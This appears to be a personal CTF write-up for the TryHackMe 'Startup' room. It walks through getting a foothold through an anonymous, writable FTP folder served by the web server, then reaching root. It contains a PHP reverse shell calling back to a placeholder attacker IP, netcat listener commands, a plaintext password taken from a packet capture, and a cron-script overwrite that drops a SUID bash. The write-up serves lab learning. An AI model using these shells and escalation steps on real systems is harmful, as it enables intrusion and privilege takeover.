# Startup

| Field | Value |
| --- | --- |
| Platform | TryHackMe |
| Difficulty | Easy |
| Link | https://tryhackme.com/room/startup |
| Plan phase | 1.3 Easy CTFs II |
| Date | 2026-12-16 |
| Time spent | ~1.5 h |

## Summary
Anonymous, world-writable FTP whose folder is served by the web server →
upload a PHP reverse shell → www-data. A leftover packet capture reveals a
user's password via Wireshark. Root via a cron-run script that calls a
user-writable `/etc/print.sh` → drop a SUID bash.

## Recon
```bash
nmap -sC -sV -oN nmap/initial <IP>
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt
```
**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd 3.0.3 | Anonymous login + writable folder |
| 22 | SSH | OpenSSH | — |
| 80 | HTTP | Apache | Spice Hut site; `/files` = FTP folder |

## Enumeration
Anonymous FTP login:
```bash
ftp <IP>        # user: anonymous, no password
ls -la          # ftp/ is drwxrwxrwx (world-writable)
```
The `ftp/` folder is served at `http://<IP>/files/ftp/` → upload-to-RCE combo.

## Initial Access (Foothold)
Create a PHP reverse shell (webshells path missing → write it manually):
```php
<?php
$sock=fsockopen("<ATTACKER_IP>",4444);
$proc=proc_open("/bin/sh -i", array(0=>$sock,1=>$sock,2=>$sock), $pipes);
?>
```
Upload via FTP and trigger via HTTP:
```bash
ftp <IP> → cd ftp → binary → put shell.php → bye
nc -lvnp 4444
# browse: http://<IP>/files/ftp/shell.php
python3 -c 'import pty;pty.spawn("/bin/bash")'   # stabilize → www-data
```

## Privilege Escalation (two stages)
**www-data → lennie (pcap creds):**
`/incidents/suspicious.pcapng` on the box. Download and open in Wireshark:
```bash
# target: cd /incidents; python3 -m http.server 8000
# attacker: wget http://<IP>:8000/suspicious.pcapng
```
Statistics → Conversations → TCP → the large non-443 stream (port 4444, 13 kB)
→ Follow TCP Stream → attacker's shell session reveals the password:
```
[sudo] password for www-data: c4ntg3t3n0ughsp1c3
```
```bash
su lennie        # password: c4ntg3t3n0ughsp1c3  → user.txt
```

**lennie → root (cron + writable script):**
```bash
cat /home/lennie/scripts/planner.sh
# #!/bin/bash
# echo $LIST > .../startup_list.txt
# /etc/print.sh                      ← runs as root via cron
ls -l /etc/print.sh                  # -rwx------ lennie lennie → writable by us!
```
Overwrite `/etc/print.sh` with a SUID-bash dropper, wait for the root cron:
```bash
echo '#!/bin/bash' > /etc/print.sh
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /etc/print.sh
# wait ~60s (startup_list.txt mtime updates = cron ran)
ls -l /tmp/rootbash                  # -rwsr-sr-x root root
/tmp/rootbash -p                     # euid=0(root)
cat /root/root.txt
```

## Flags
- [x] user — `/home/lennie/user.txt`
- [x] root — `/root/root.txt`
- Secret spicy soup recipe: `love` (from `/recipe.txt`)
- lennie password (from pcap): c4ntg3t3n0ughsp1c3

## Lessons Learned
- New technique or tool: anonymous+writable FTP served by web → upload RCE;
  Wireshark `Follow TCP Stream` + `Statistics → Conversations` to extract
  plaintext creds from a pcap; cron + user-writable script → SUID bash root.
- Mistake to avoid next time:
  (1) jumped to `hydra` SSH brute force twice — wrong; creds came from
  enumeration (anon FTP, pcap). Brute force is last resort, not first.